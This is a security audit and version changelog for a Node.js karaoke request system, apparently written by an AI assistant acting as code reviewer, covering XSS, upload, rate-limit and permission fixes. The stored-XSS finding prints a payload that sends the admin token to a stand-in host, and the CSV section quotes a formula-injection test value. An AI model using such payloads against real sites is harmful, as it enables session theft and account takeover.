# Security Audit — Karaoke Request System v3.1

Date: December 1, 2026. Auditor: Muse (Bruce's assistant), acting as a
code reviewer before deployment. Scope: the whole package — `server.js`
(~2,400 lines), all four front-end pages, `install.sh`, `karaoke.service`,
`karaoke.nginx`, `.env.example`. Method: full read of every file, plus a
live test run against a fresh server (60 automated checks, all passing —
see "Live tests" below), plus web research on the attack classes Bruce
asked about.

## The PHP and SQL question, first

Bruce asked for the audit to cover "the latest PHP and SQL attacks that
recently happened". The short answer: **neither applies directly, and
the equivalents were checked anyway.**

- **PHP:** the recent headline PHP flaws are CVE-2024-4577 (PHP-CGI
  argument injection, CVSS 9.8, on CISA's exploited list and still used
  in ransomware in 2026) and CVE-2024-8925 (PHP-FPM auth bypass). This
  app runs **no PHP at all** — Node.js only, no CGI, no FPM. There is
  nothing to patch, and no PHP tooling should be added to the stack.
- **SQL injection:** still the most-exploited class in 2025-2026
  (WordPress Relevanssi, Ghost CMS, Drupal, LiteLLM, Arista VeloCloud,
  Roundcube, Cisco Secure Email Gateway — all had SQLi CVEs in the
  last year). This app has **no SQL database** — storage is plain JSON
  files. The equivalent risk here is unsanitized input reaching a
  query, merge, or execution sink. Checked: search uses normalized-text
  matching (no query language), there is no `eval`, no `Object.assign`
  merge of user data, no shell, no template evaluation, and singer
  suggestion URLs are stored but never fetched server-side. The one
  real prototype-pollution surface (Express's extended query parser,
  CVE-2024-51999) is closed by setting the query parser to `simple`.

## Findings — fixed in v3.1

### CRITICAL — Stored XSS, singer → admin (FIXED)

`escapeHTML` converts `'` to `&#39;`, but the browser HTML-decodes
attribute values before JavaScript parses an inline `onclick`, so data
interpolated into single-quoted JS strings inside
`onclick="fn('${escapeHTML(x)}')"` broke out and executed in the
admin's browser. A singer could have named themselves
`x'); fetch('https://evil.example/?t=' + sessionStorage.adminToken); //`
and stolen the admin's login token the next time the host opened the
singer detail view — full account takeover.

Fixed by converting every affected spot to `data-*` attributes plus
`this.dataset` (`openSingerDetail`, `addHistorySongToQueue`,
`smAddHistorySong`, `selectSingerModeSong`, `openEditSongModal` /
`deleteSong`, `singAgain`, `openQrModal`, `resetHostPassword`,
`deleteHost`). Verified clean: no remaining `onclick` handler
interpolates user data into a JS string (the only `${...}` left inside
`onclick` are server-generated numeric ids and a hardcoded color list),
and the no-op `.replace(/'/g, "\\'")` is gone. Rule comments were added
above `escapeHTML` in `admin.html` and `index.html`: it is for TEXT and
double-quoted attribute values only, never for JS strings.

### HIGH — Logo upload stored XSS (FIXED)

The multer filter checked only the client-supplied mimetype, and the
stored extension came from the original filename unvalidated. An
`.html` (or `.svg`) file claiming `image/png` was stored in
`public/uploads/` and served same-origin by `express.static` — a stored
XSS that runs in the admin's browser on the app's own origin.

Fixed three ways: the upload now uses memory storage with an extension
allowlist (`.png/.jpg/.jpeg/.gif/.webp`) **and** magic-byte validation
of the actual file content before anything is written to disk; files
are saved under server-generated names; and `/uploads` is served with
`X-Content-Type-Options: nosniff` plus
`Content-Security-Policy: default-src 'none'; sandbox`, so even a
smuggled file can never execute as a page. (The header mount must sit
*before* the general static mount, or Express serves the file first and
the headers never run — that ordering bug was caught by the live tests,
see below.) Old logo files are now deleted when a venue's logo is
replaced or the venue is deleted.

### HIGH — No rate limiting (FIXED)

Login could be brute-forced without limit; every public POST triggered
a `saveHost` (four file writes), so a flood of song requests was also a
disk-write amplifier; and the request inbox grew without bound.

Fixed with a small in-memory limiter (no new dependency): 20 login /
owner-creation attempts per IP per 15 minutes, 60 public writes per IP
per minute. The inbox now caps at 500 as a safety valve. `trust proxy`
is set to `loopback` so `req.ip` is the real client behind the nginx
proxy (the nginx template already forwards `X-Forwarded-For`).

### HIGH — First-boot owner takeover window (FIXED)

A non-interactive fresh install left owner creation to the web wizard.
If port 12345 was reachable before the wizard ran, anyone who found it
first could create the owner account and own the server.

Fixed: a non-interactive install with no credentials now auto-generates
an owner login, writes it to `.env`, and prints it prominently.
Interactive installs keep the wizard option, and the install summary
now warns to run the wizard immediately when no owner exists yet.

### MEDIUM — No security headers (FIXED, except CSP)

Added `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`,
`Referrer-Policy: no-referrer`, and `app.disable('x-powered-by')`.
A full Content-Security-Policy is deliberately **not** set: the pages
use inline scripts and the Tailwind CDN, which a strict CSP would
break. That is accepted for now and listed under "Accepted risks".

### MEDIUM — `express.json()` 100 KB default broke big imports (FIXED)

A ~10,000-row import-confirm payload is ~800 KB, so the old default
rejected it with a 413. Raised to 2 MB, which still bounds abuse.

### MEDIUM — Auth timing oracle (FIXED)

Unknown usernames returned instantly while real ones paid the scrypt
cost, letting an attacker enumerate usernames by timing. Login now
always runs a scrypt check (against a dummy hash for unknown users).

### MEDIUM — Logout and password change didn't invalidate tokens (FIXED)

Tokens lived until server restart, and changing a password left every
other session valid. Added `POST /api/logout` (the dashboard calls it),
and a password change now invalidates all of the account's *other*
tokens (the session that made the change stays valid).

### MEDIUM — CSV formula injection in both exports (FIXED)

Singer names and song titles flow into the history and song CSV
exports. A cell starting with `=`, `+`, `-`, `@`, `|`, or `%` executes
as a formula when the file is opened in Excel. Both exports now route
through a shared `csvCell` helper that prefixes such cells with `'`.

### MEDIUM — CPU denial of service in song search (FIXED)

`/api/songs?q=` scanned ~96,000 songs with an unbounded, unbounded-term
query. The query is now sliced to 100 characters and at most 5 terms.

### MEDIUM — Uncapped fields on public and admin writes (FIXED)

`/api/request` stored artist/title unbounded and its duplicate guard
was case/whitespace-sensitive (a differently-cased re-post bypassed
it). Fields are now cleaned and sliced (name 60, artist/title 120)
*before* the cap and duplicate checks, and the guard is
accent-insensitive (`foldText`). The same treatment was applied to
add-from-history, queue edit (pitch now validated to -4..+4 and stored
in the same `+2`/`0` format as web requests), song add/edit,
suggestion add-to-library (now accent-insensitive too), import-confirm
decisions (200 chars), and venue create/update (name 80, ticker/subheader 200).

### MEDIUM — Import parsing: row caps and a crash risk (FIXED)

`/api/upload` (replace) had no row cap at all; `import-preview` capped
at 10,000 rows but destroyed its stream with an error that had no
listener on the source stream. Both upload paths now share a
`parseSongsCsv` helper: row caps (10,000 preview / 200,000 replace),
200-char field slices, and every stream error and over-limit case
reaches the callback exactly once. The over-limit case was live-tested:
400 response, server stays up.

### MEDIUM — Poll vote stuffing (FIXED)

Votes were unlimited per person. Each browser now gets a random
`karaoke_voter` cookie (HttpOnly, SameSite=Lax); the poll stores only
SHA-256 hashes of voter ids, and a second vote from the same browser
is rejected. Per-IP limiting was deliberately *not* used: a whole bar
shares one Wi-Fi address. Clearing cookies still lets someone vote
again — accepted residual risk. The voter-hash list is stripped from
every public poll response.

### LOW — Query parser (FIXED)

`app.set('query parser', 'simple')`: values stay plain strings, no
qs-style nested objects (the CVE-2024-51999 prototype-pollution class).

### LOW — `verifyPassword` crash on malformed hashes (FIXED)

`timingSafeEqual` throws when the buffers differ in length (a
hand-edited or truncated hash in `accounts.json`). Now returns false
instead of crashing the request. The plain-text fallback for
hand-edited accounts stays.

### LOW — UFW could lock the deployer out of SSH (FIXED)

`setup-web` allowed only port 22 before enabling UFW. A deployer who
SSHs in on a custom port would be locked out. The installer now asks
for the SSH port (default 22, `SSH_PORT` env override) and allows that
port. The domain given to `setup-web` is also validated before it goes
into `sed` and nginx (a `/` or `&` in it used to corrupt the config).

### LOW — Backups missed the new config files (FIXED)

`backup_current` / rollback covered code and `.env` but not
`server-email.json` or `setup.json`. Both are now included.

### LOW — Secrets at rest were world-readable (FIXED)

`.env` was written 0644 (it holds the owner password). The installer
now `chmod 600`s `.env`, `accounts.json` and `server-email.json` are
written 0600 by the server, and `reset-owner-password` writes
atomically (temp file + rename) with 0600.

### LOW — `npm install` ran package install scripts as root (FIXED)

Both install paths now pass `--ignore-scripts`. None of this package's
dependencies need install scripts.

## Two more bugs the live tests caught

These were not in the original audit list; the v3.1 test run found them
and they are fixed and re-tested:

1. **SMTP migration was silently dropping the old settings.**
   `migrateLegacyInto` builds a fresh host state from the v2 files and
   only copies known fields — it dropped the old per-host `email`
   block before `migrateServerEmail` could read it, and
   `migrateServerEmail` also defaulted `enabled` to false (v3.0 had no
   enabled toggle; a configured host meant mail was on) and only
   looked for `fromAddress` (the old field was `smtpFrom`). Fixed:
   the migration preserves the raw email block, the adopter checks
   both the owner state and the legacy root `state.json`, `enabled`
   defaults to true when a host is present, and `smtpFrom` is accepted
   as the from address.
2. **The `/uploads` security headers never ran.** The general static
   mount was registered before the `/uploads` mount, so Express served
   logo files itself and the header middleware never fired. Fixed by
   ordering the mounts correctly, with a comment explaining why the
   order matters.

## Accepted risks (documented, not fixed)

- **No full CSP.** Inline scripts + Tailwind CDN. The `/uploads`
  sandbox CSP (above) covers the worst case. A nonce-based CSP is
  future work if the front end is ever refactored.
- **No file locking.** Single Node process, low concurrency; JSON
  writes are atomic (tmp + rename) but the read-modify-write cycle is
  not locked. Last write wins at this scale.
- **Tokens never expire** (except on restart). Now mitigated by logout
  and password-change invalidation. Sessions with expiry would be the
  next step if this ever serves untrusted admins.
- **Secrets at rest:** the SMTP password sits in `server-email.json`
  (now 0600, owner-only). Account passwords are scrypt-hashed.
  No encryption at rest beyond filesystem permissions.
- **No automated tests in the package.** Everything here was verified
  by hand against a live test server (60 checks, below). Worth adding
  first if the project grows a test suite.
- **`.env` loader ignores comments and quotes** (hand-rolled, not
  dotenv). Works for the documented values; quoted values keep their
  quotes.
- **Global error handler returns 400 for everything**, including
  some 500-class failures. Cosmetic.
- **`ownerAccount()` would crash on an empty accounts array** — but
  it is unreachable through the API because the setup gate returns 503
  before any owner exists.
- **Poll single-vote is per browser, not per person** (cookie
  clearing bypasses it). Accepted: the alternative (per-IP) would
  block a whole bar.
- **A host could point the server SMTP host at internal addresses**
  (SSRF-ish probe). SMTP setup is owner-only now, and hosts are
  semi-trusted; accepted.
- **NodeSource `curl | bash` and `npm install` as root** in
  `install.sh` are standard practice for this kind of installer; the
  supply-chain trust is on NodeSource and npm.
- **Data backups are the operator's job.** `install.sh` backs up code
  only, by design; `songs.json`, `accounts.json`, and `hosts/` are
  never touched by install/update/rollback.

## Live tests (v3.1, December 1, 2026)

A fresh copy of the package was booted twice in `/tmp/karaoke-v31test`
against a local SMTP sink (127.0.0.1:2525). **60 checks, 60 passed.**

- **Migration:** a seeded v2 install (root `state.json` with the old
  per-host SMTP block + `.env` owner) adopts its SMTP into
  `server-email.json` and the owner can log in.
- **Wizard:** pages redirect to the wizard until setup completes;
  owner creation, second-owner rejection, venue + songs + complete,
  then the singer page serves.
- **Auth:** wrong password and unknown user both 401; security
  headers present (`nosniff`, `X-Frame-Options: DENY`,
  `Referrer-Policy`, no `X-Powered-By`); login rate-limits after
  20 attempts/15 min; public endpoints after 60/min.
- **Logo upload:** an `.html` file with an `image/png` mimetype is
  rejected (400) and never written; a real PNG is accepted under a
  server-generated name and served with the sandbox CSP + nosniff.
- **CSV exports:** a `=2+5+cmd|...` title is neutralized in the export.
- **Duplicate guards:** song add and song requests reject
  case-differing duplicates; over-long fields are sliced (artist 200,
  request artist/title 120).
- **Polls:** first vote sets the voter cookie; a second vote from the
  same browser is rejected; a different browser can vote; voter hashes
  never appear in any public poll response.
- **Email (new in v3.1):** owner saves server SMTP, host sets only
  their notify address; a suggestion produces exactly one email to the
  host with **no song details in it**; a comment produces one email
  with no comment text; a host gets 403 on the server-email endpoints;
  the test-email endpoint works. (Subjects are QP-encoded by
  nodemailer because of the 🎤 emoji — that is cosmetic.)
- **Import:** a 10,001-row cover file is rejected with 400 and the
  server stays up; preview classifies new/duplicate/possible
  correctly; a 3,000-decision (~300 KB) confirm is accepted (it used
  to 413 at the old 100 KB body limit).
- **Sessions:** logout invalidates the token; a password change keeps
  the current session, kills the old password, and the new password
  works; a fresh login after the change works.
- **Search:** a 5,000-character query returns fast and bounded.

## Files changed in v3.1

- `server.js` — all server-side fixes above, plus the v3.1 Messages
  email rework (server-level SMTP in `server-email.json`, one
  notification email per suggestion/comment to the venue's host, no
  details in the email, one Messages section in the dashboard).
- `public/admin.html` — Messages section replaces the two separate
  suggestion/comment buttons; logout now calls the server.
- `public/setup.html` — wizard step 5 is now server SMTP + the
  owner's notification email.
- `install.sh` — version 3.1, SSH-port prompt, domain validation,
  non-interactive owner generation, backup/rollback of
  `server-email.json` + `setup.json`, `--ignore-scripts`,
  `.env` 0600, atomic password reset.
- `package.json` — version 3.1.0. `.env.example` — v3.1, SMTP block
  documented, no default password shipped.

---

## v3.2 addendum — owner/host permissions + footer options (Dec 1, 2026)

After the v3.1 audit, Bruce asked for a permissions split: the song
library (Database menu + Songs button) is owner-only, hosts keep
their own settings (notification email, tip settings, request
options), SMTP stays owner-only, and the owner gets company-wide
footer toggles.

### What changed

- **Server-side enforcement, not just hidden buttons.** All eight
  song-library endpoints (`/api/songs/manage`, `/:index/edit`,
  `/:index/delete`, `/api/songs/add`, `/api/songs/export`,
  `/api/upload`, `/api/songs/import-preview`,
  `/api/songs/import-confirm`) now carry `requireOwner` after
  `requireAdmin`. A host who knows the API addresses gets 403.
  The public singer search (`GET /api/songs`) is untouched.
- **Dashboard hides the buttons** for hosts (`databaseNavBtn`,
  `songsNavBtn` toggled in `applyAccountUI`, same pattern as the
  owner-only Hosts button).
- **Footer options** (`server-settings.json`, defaults all on):
  owner-only `GET/POST /api/admin/footer-settings`; the flags ride
  along in the public `/api/settings` response and the admin
  `/api/admin/settings` response, so the singer pages need no extra
  request. The singer pages treat the owner flags as a master
  switch on top of the host's own settings. The owner edits them in
  Settings > Footer options (all hosts); hosts see a note when the
  owner has switched their tip or history button off.
- **Deliberate exception:** `/api/admin/suggestions/:id/add-to-library`
  stays available to hosts. It adds one singer-suggested song at a
  time from Messages; it is part of the Messages workflow, not
  library management. If the owner wants that locked down too, it
  is one middleware addition.
- `install.sh` backs up and restores `server-settings.json` alongside
  `server-email.json` and `setup.json`.

### Process incident (worth recording)

While applying these changes, the first edit pass corrupted
`server.js`: a `parseSongsCsv` function ended up duplicated with a
mangled line (`finish(null/ over-limit case...`), and the
server-settings helper edit was silently lost. The cause was most
likely several edits to the same file running in parallel. The file
was restored from the verified v3.1 package, the changes were
re-applied one at a time, and the result was diffed against v3.1:
the only differences are the intended ones, and `node --check`
passes. Lesson for future edits: never batch parallel edits to the
same file; apply sequentially and diff after.

### Tests

- The full v3.1 suite (60 checks) was re-run against the v3.2 code
  and passes, plus a new Phase C set covering: host 403 on all eight
  song endpoints, host 403 on footer-settings read/write, owner
  footer save + persistence + singer-page flags, host settings
  still saving (tip, notify email, request toggles), and the
  Messages add-to-library still working for a host.

---

## v3.3 addendum (2026-12-01)

Four changes, all permission-shaped. Nothing in the v3.1 findings
changed; this addendum only covers what v3.3 adds and fixes.

### 1. Add-to-library is owner-only now (v3.2 exception closed)

- `POST /api/admin/suggestions/:id/add-to-library` now carries
  `requireOwner`. A host (or manager) gets 403. The button is hidden
  for non-owners in Messages.
- The owner needs to see what singers asked for at other hosts'
  venues, so there is a new owner-only endpoint,
  `GET /api/admin/all-messages`, returning every host's suggestions
  and comments, each tagged with the host it came from, newest first,
  capped at 500. The owner's Messages modal has a My venues /
  All hosts switch; in All hosts the owner can add any suggestion
  to the library (via `hostId` in the request body) and can also
  mark reviewed / decline / delete / mark read on a host's messages.
  Hosts passing a `hostId` for someone else's inbox are ignored:
  `messageHostEntry()` only honors it for the owner.
- The owner's Messages badge now counts new messages across all
  hosts, so a singer asking for a song at any venue shows up.

### 2. Manager role

- Roles are now owner / manager / host. Managers are hosts with two
  extra powers: create host accounts and reset host passwords.
- Enforcement (server-side, not just hidden buttons):
  - `GET /api/admin/hosts` and `POST /api/admin/hosts` are
    `requireManager` (owner or manager). A manager creating an
    account always gets a regular host, even if they ask for a
    manager or owner role; only the owner can create a manager.
  - `POST /api/admin/hosts/:id/reset-password` is `requireManager`,
    plus a guard: a manager may only reset a regular host's
    password, never the owner's or another manager's. The owner
    can reset anyone's.
  - `POST /api/admin/hosts/:id/role` (new) is owner-only, accepts
    only `host` or `manager`, and refuses to change the owner's
    role or the caller's own role (that would lock the server out
    of owner functions or let someone promote themselves).
  - `DELETE /api/admin/hosts/:id` stays owner-only, with the
    existing guards (cannot delete the owner, cannot delete
    yourself).
- Managers cannot touch server-wide settings (SMTP, footer
  options), the song library, or other managers. The Hosts button
  in the nav now shows for owner + manager; the Owner portal
  button shows for the owner only.

### 3. Tips are per-venue now

- `tipEnabled` / `tipUrl` / `tipLabel` moved from host settings to
  the venue record. The venue create/update endpoints accept and
  validate them (URL must be empty or `http(s)://`, label capped
  at 60 chars), and the Venue screen in the dashboard edits them.
- Public `GET /api/settings` now merges the resolved venue's tip
  fields over the host settings, so the singer pages needed no
  change: they still read `tipEnabled` / `tipUrl` / `tipLabel`
  from the same response.
- Backfill: venues created before v3.3 inherit the host's old tip
  settings on first load, so existing tip buttons keep working.
  Host-level tip fields in `POST /api/admin/settings` are still
  accepted (old admin pages in a browser cache) but no longer
  drive anything.
- The owner's footer toggle for tips is still the master switch on
  top of each venue's setting.

### 4. Owner portal (SMTP + server-wide settings moved out of Settings)

- **Owner-checked, then moved anyway.** Bruce verified under a
  test host account that the SMTP settings are NOT visible to
  hosts: the v3.2 gating worked. The move is still the right call
  (his ask): it puts owner-only settings in their own portal
  instead of inside the shared Settings screen, and it removes a
  latent weakness in how the section was shown — a one-way
  `classList.remove('hidden')` that never re-hid the section, so
  in theory it could have stayed un-hidden if sessions changed
  in the same tab without a reload. The save endpoint always
  refused non-owners (403, verified), and no values were ever
  returned to a non-owner.
- Fix: SMTP (Server Email) and the server-wide footer options now
  live in a dedicated **Owner portal** modal, reachable only from
  an owner-only nav button, with both endpoints owner-only
  server-side. The sections are gone from the shared Settings
  modal entirely, so the show/hide weakness cannot recur. The
  portal loads its values fresh on every open.
- The footer toggles themselves are unchanged (company-wide master
  switches, defaults all on, in `server-settings.json`).

### Tests (v3.3)

- The original v3.1 harness was lost when /tmp was cleaned between
  turns, so the v3.3 run rebuilt it: a 35-check regression set
  covering wizard, auth, host 403 on server email, host settings,
  SMTP config + notification email flow (local sink), import
  caps/classification, long search, logout + password-change
  invalidation, and logo validation. **35/35 pass.**
- Phase C (permissions + footer, updated for v3.3: host
  add-to-library now expects 403, owner add-to-library on a host's
  suggestion via `hostId` expects 200): **37/37 pass.**
- Phase D (new in v3.3): manager creation and role forcing,
  manager host-list access, manager reset-password guards (host
  yes, owner no, other manager no), manager blocked from delete /
  role change / server-email / footer-settings / song endpoints /
  all-messages, owner role changes (promote, demote, owner role
  rejected, own role rejected), tip per venue (create with tip
  fields, `/api/settings` returns the venue's tip values and not
  the host's, update, non-http URL dropped, backfill of a pre-v3.3
  venue after restart), and the All Hosts messages flow (owner
  sees a host's suggestion and comment, adds the song, marks
  reviewed/read via hostId; a host passing another host's id gets
  404). **35/35 pass.**
- Not re-run in v3.3: install.sh update/rollback/password-reset and
  the toolbar layout checks. Those were verified in the v3.1/v3.2
  runs and are untouched by v3.3 except the version string
  (`bash -n install.sh` passes; the zip verification extracts and
  syntax-checks).

---

## v3.4 addendum (2026-12-01) — poll history delete/clear, newest first, sticky dialog buttons

### 1. Poll history management

- **New endpoints (admin-only, own data).**
  `DELETE /api/polls/:venueId/:month/:year` deletes one month's
  poll for one venue; the poll is found by its natural key (venue
  + month + year), since polls have no id of their own. The venue
  must belong to the caller, so a host cannot delete another
  host's poll (404 for a foreign venue id, 404 for a missing
  month). `POST /api/polls/clear` deletes every poll the calling
  host has, across all venues, and returns the count.
- **Scope note.** Clear-all is host-wide, not per-venue, because
  the history modal lists all venues together. The confirm dialog
  states the count and that it covers all venues including the
  current month's live poll, so the scope is visible before the
  click. Deleting the current month's live poll leaves singers
  with no poll until the host saves a new one in Poll Manager;
  that is the host's explicit choice, confirmed in the dialog.
- **History order.** `GET /api/polls/history` now sorts newest
  first (year desc, then month desc). The sort is server-side so
  every consumer sees the same order.

### 2. Sticky dialog buttons

- The bottom button row of every long dialog in the dashboard
  (venue form, Poll Manager, Poll History, Singer History,
  singer detail, Singer Mode, QR, Settings, Owner portal,
  Messages, Hosts, Songs, Database import) and the singer's My
  Song History dialog is now `sticky bottom-0` with an opaque
  white background, a top border, and full-bleed padding, so the
  buttons stay visible at the bottom of the box while the list
  above scrolls. Short dialogs (change password, add/edit song,
  edit queue entry) already fit on screen and were not changed.
- The Settings dialog's "Settings saved." message moved inside
  the sticky footer, above the buttons, so it stays visible after
  saving instead of scrolling away underneath the footer.
- This is a CSS-only change (Tailwind `sticky` classes). No
  JavaScript behavior changed: the buttons keep their ids and
  handlers, and the modal show/hide logic is untouched. The
  risk is cosmetic (a footer that overlaps content on a very
  narrow screen), not data loss.

### 3. v3.3 superseded before install

- v3.3 was packaged (deploy + source-review zips) but never
  installed. v3.4 includes all of v3.3 plus the changes above.
  Install v3.4, not v3.3.

### Tests (v3.4)

- Phase E (new): poll history order (three months saved,
  returned newest first), delete one month (200, gone from
  history, other months intact), delete a missing month (404),
  delete with a foreign venue id (404), clear-all (200, count
  returned, history empty, live poll gone), clear-all with no
  polls (200, cleared 0), re-save after clear recreates the
  poll, and static checks that every scrolling modal's button
  row carries the sticky classes and the poll history modal has
  the per-month Delete and Clear All buttons.
- The v3.3 regression (35), Phase C (37), and Phase D (35)
  suites were re-run against the v3.4 code.

### 4. Known issue (pre-existing, NOT fixed in v3.4)

- **The setup wizard leaves two venues.** `defaultHostState()`
  creates a placeholder venue ("<Owner>'s Venue") with a default
  poll, and the wizard's venue step (`/api/setup/venue`) then
  ADDS the venue the owner typed instead of renaming the
  placeholder. A fresh install therefore starts with two venues
  and two current-month polls. This predates v3.4 (it is in the
  v3.0 wizard flow) and the v3.4 poll tests caught it only
  because the history count came out one higher than expected.
  Not fixed here: the fix (rename the placeholder venue in the
  wizard step, or stop creating one in `defaultHostState()`)
  changes first-run behavior and needs the owner's call. The
  owner can delete the spare venue from the dashboard today.

---

## v3.5 addendum (2026-12-01) — rotation auto-advance, keep singers on next rotation, Add Rotation, Singer Mode one-tap add, sticky footer gap

### 1. Rotation auto-advance

- New helper `maybeAdvanceRotation(h)`: after a singer is marked
  sung, if no non-paused entry remains in the current rotation
  and a non-paused entry exists in a later rotation,
  `currentRotation` increments. It is called from both sung
  endpoints (`/api/queue/:id/sung` and `/api/queue/:id/done`,
  which is the same action under another name). The response now
  carries `currentRotation` and `advanced` so the caller can see
  what happened; the dashboard re-fetches anyway.
- It is deliberately NOT called from the remove endpoint:
  removing a singer is not singing, and auto-advancing there
  would move the next singer's request into a new rotation
  number the host did not ask for.
- Paused singers do not block the advance and are not moved:
  they keep their old rotation number. When one unpauses, the
  dashboard shows them under their old rotation header, which
  is the existing behavior for old rotations.

### 2. Next rotation keeps singers

- `POST /api/rotation/next` no longer filters the queue down to
  entries above the current rotation. Entries at or below the
  current rotation get their rotation set to `currentRotation +
  1` instead, so nobody is deleted by a mistaken tap. Moving
  the boundary back restores them. The confirm dialog in the
  dashboard was reworded to say so.

### 3. Add Rotation button

- The purple "Next Rotation" divider bar is rendered only when
  a later rotation has entries, so it can disappear entirely
  (move every next-rotation song up with the arrow, and the bar
  is gone along with the only button that could split the queue
  again). The dashboard now shows an **+ Add Rotation** button
  under the queue when there is no next rotation and the current
  rotation has at least 2 singers. It reuses the existing
  `move-boundary` "down" endpoint, which moves the last
  current-rotation singer into rotation `currentRotation + 1`.
  No new endpoint, no new server state: the bar reappears
  because a later rotation exists again.

### 4. Singer Mode one-tap add

- `selectSingerModeSong()` now adds the song immediately when
  the singer's name and initials are filled in, and
  `addSingerModeSong()` closes the dialog on success instead of
  leaving it open with an "Added!" note. The green "+ Add to
  Rotation" button is removed from the dialog. When the name or
  initials are missing, tapping a song shows a hint to fill
  them in first, then tap the song again; nothing is added.
- The history path (`smAddHistorySong`, "+ Add to Queue" per
  song) already added in one tap and is unchanged, including its
  confirmation alert.

### 5. Sticky footer gap

- The pinned button bar in the long dialogs sat a few pixels
  above the bottom edge, with scrolling list items visible
  underneath it. Cause: the dialog panel's `p-6` bottom padding
  sits below the last child, and a sticky element cannot move
  past its containing block, so the bar stopped at the padding
  instead of the panel edge. Fix: the 13 scrolling dashboard
  panels and the singer's My Song History panel now use
  `px-6 pt-6 pb-0` (the singer panel keeps its `sm:` padding
  variants). The button bar's own `pb-4` is now the only space
  below the buttons, and the bar sits flush at the panel's
  bottom edge. CSS only; no JavaScript changed.

### Tests (v3.5)

- Phase F (new): auto-advance after the last singer of a
  rotation is marked sung (rotation increments, next rotation
  becomes current, sung list keeps the singer), no advance when
  nobody is waiting in a later rotation, no advance when a
  paused singer is the only one left in the current rotation,
  next-rotation keeps stragglers (they move to the new rotation
  number instead of being deleted), Add Rotation splits the last
  singer into a new next rotation and the divider reappears,
  Singer Mode select-add flow (name present adds and the dialog
  would close; name missing adds nothing), and static checks
  that all 13 dashboard panels plus the singer history panel
  have no bottom padding under the sticky footer.
- The v3.4 regression (35), Phase C (37), Phase D (35), and
  Phase E (23) suites were re-run against the v3.5 code.

---

## v3.6 addendum (2026-12-01) — setup wizard renames the placeholder venue

### 1. The fix

- `POST /api/setup/venue` used to always create a new venue and
  push a second default poll. A fresh install therefore started
  with two venues ("Default Venue" from account creation, plus
  the one typed in the wizard) and two current-month polls. The
  endpoint now checks first: if the host still has exactly one
  live venue and its name is the placeholder ("Default Venue",
  "<Owner>'s Venue" for a legacy migration, or
  "<displayName>'s Venue"), it renames that venue to the typed
  name, applies the typed color, and returns it with
  `renamed: true`. No second venue is created and no second
  poll is pushed; the placeholder's existing code and default
  poll carry over. If the placeholder is gone (or the host
  already has more than one venue), the endpoint creates a
  venue exactly as before.
- The wizard page (`setup.html`) needed no change: it posts the
  name and color and moves on, and the response shape is the
  same apart from the added `renamed` flag.
- The placeholder name is "Default Venue" on a fresh install,
  not "<Owner>'s Venue": the host state is created lazily on
  the first authenticated request with no display name, so
  `defaultVenue('')` applies. The earlier notes that called it
  "<Owner>'s Venue" were wrong on the name; the rename check
  covers all three names anyway.

### Tests (v3.6)

- Phase G (new): fresh wizard setup leaves one venue named
  "Default Venue"; the venue step renames it to the typed name
  (`renamed: true`), still one venue, code unchanged and
  non-empty, and only one current-month poll exists; calling the
  venue step a second time creates a second venue (the
  placeholder is gone, so the old path runs).
- The v3.5 regression (35), Phase C (37), Phase D (35),
  Phase E (23, with the two-venue assumption corrected to one),
  and Phase F (25) suites were re-run against the v3.6 code.

---

## v3.7 addendum (2026-12-01) - player sync + H1/H2 fixes

### 1. H1 fixed: `/api/setup/songs` was not owner-only and not setup-gated

- **The hole:** the endpoint carried `requireAdmin` only. Any host account could add songs to the shared library at any time, including long after setup finished, bypassing the v3.2/v3.3 owner-only library rule. It also stored artist/title unbounded (the other song endpoints slice to 200 chars).
- **The fix:** `requireOwner` after `requireAdmin`, a 400 when `isSetupComplete()` is already true ("Setup is already complete. Add songs from the dashboard (Songs menu) instead."), and artist/title sliced to 200 chars. Live-tested: host gets 403, owner after setup gets 400, owner during setup can still add (see TESTS.md).

### 2. H2 fixed: default bind host + loud certbot failure

- **The hole:** `server.js` defaulted `BIND_HOST` to `0.0.0.0`, so a bare install (no `setup-web` run yet) listened on the whole network on port 12345. And `setup-web` treated a certbot failure as a warning and carried on, so an operator could walk away believing HTTPS was live when it was not.
- **The fix:** the server default is now `127.0.0.1`; `install.sh` pins `BIND_HOST=127.0.0.1` in `.env` on every install/update (the existing `setup-web` pin stays). A certbot failure now prints a prominent `CERTBOT FAILED - NO HTTPS CERTIFICATE` banner to stderr and `die`s, so `setup-web` exits non-zero. Verified by code-path inspection and `bash -n`; certbot was not run for real in this environment (see TESTS.md).

### 3. Review note: the new player endpoints

The player sync surface was reviewed with the same lens as the v3.1 audit. What was checked and what holds:

- **Token storage:** the venue record stores only the SHA-256 hex of the link token (`playerTokenHash`). The plaintext token exists only in the one response that generates it. No endpoint returns the hash: `publicVenue()` strips it from every venue object the server sends (`/api/venues`, venue create/update/code, `/api/config`, wizard venue step). The token is 32 random bytes (64 hex chars).
- **Token compare:** `playerTokenMatches()` hashes the presented token and compares with `crypto.timingSafeEqual` on equal-length buffers, returning false (never throwing) on a length mismatch, the same pattern as `verifyPassword`. A missing token, a missing stored hash, or a venue with no link at all all fail closed to 401.
- **Auth scope:** the player routes resolve the venue by its public short code (case-insensitive, uppercased server-side). Unknown code is 404, and the 404 comes before any token check, so it leaks nothing about tokens. The player token grants exactly the three player endpoints for that one venue: sync, inbox, ack. It cannot read or touch any admin endpoint (those need an admin session token), and it cannot reach other venues.
- **Rate limiting:** all three player endpoints sit behind the existing `publicLimiter` (60/min per IP), the same limiter as the public singer writes.
- **No song files accepted:** the sync endpoint takes JSON only. Queue, sung, and catalog entries are rebuilt field-by-field by the `cleanPlayer*` helpers (string slices, ints clamped, unknown fields dropped), so a sync can never store a file, a path, or an unbounded string. Catalog entries are metadata only (trackId/artist/title/key/genre); the server has no upload path for audio, video, or CDG anywhere in the player flow.
- **Bounds:** queue and sung lists are capped at 500 entries, catalog at 200,000 entries, pending requests at 500 (same safety valve as the local inbox), set-pitch semitones clamped to -5..+5, sync pitch clamped to -5..+5, rotations clamped to >= 1. The 2 MB JSON body cap still applies.
- **Admin player endpoints:** all `requireAdmin` plus an own-venue check (`ownPlayerVenue` returns 404 for a foreign venue id, same as the other venue endpoints). `player-command` rejects an unknown type with 400 and refuses (400) when no player is linked. Command ids are server-generated (`cmd-` + timestamp + random). Revoking a token only deletes the hash; the player's synced state files stay on disk and are inert without a token.
- **Unlinked venues unchanged:** the player branch in `POST /api/request` runs only when the resolved venue has `playerTokenHash` set. Otherwise the local inbox push runs byte-for-byte as before (same cap, same duplicate guard, same response shape). `/api/songs` falls back to the global library whenever the venue has no mirrored catalog or the catalog is empty.
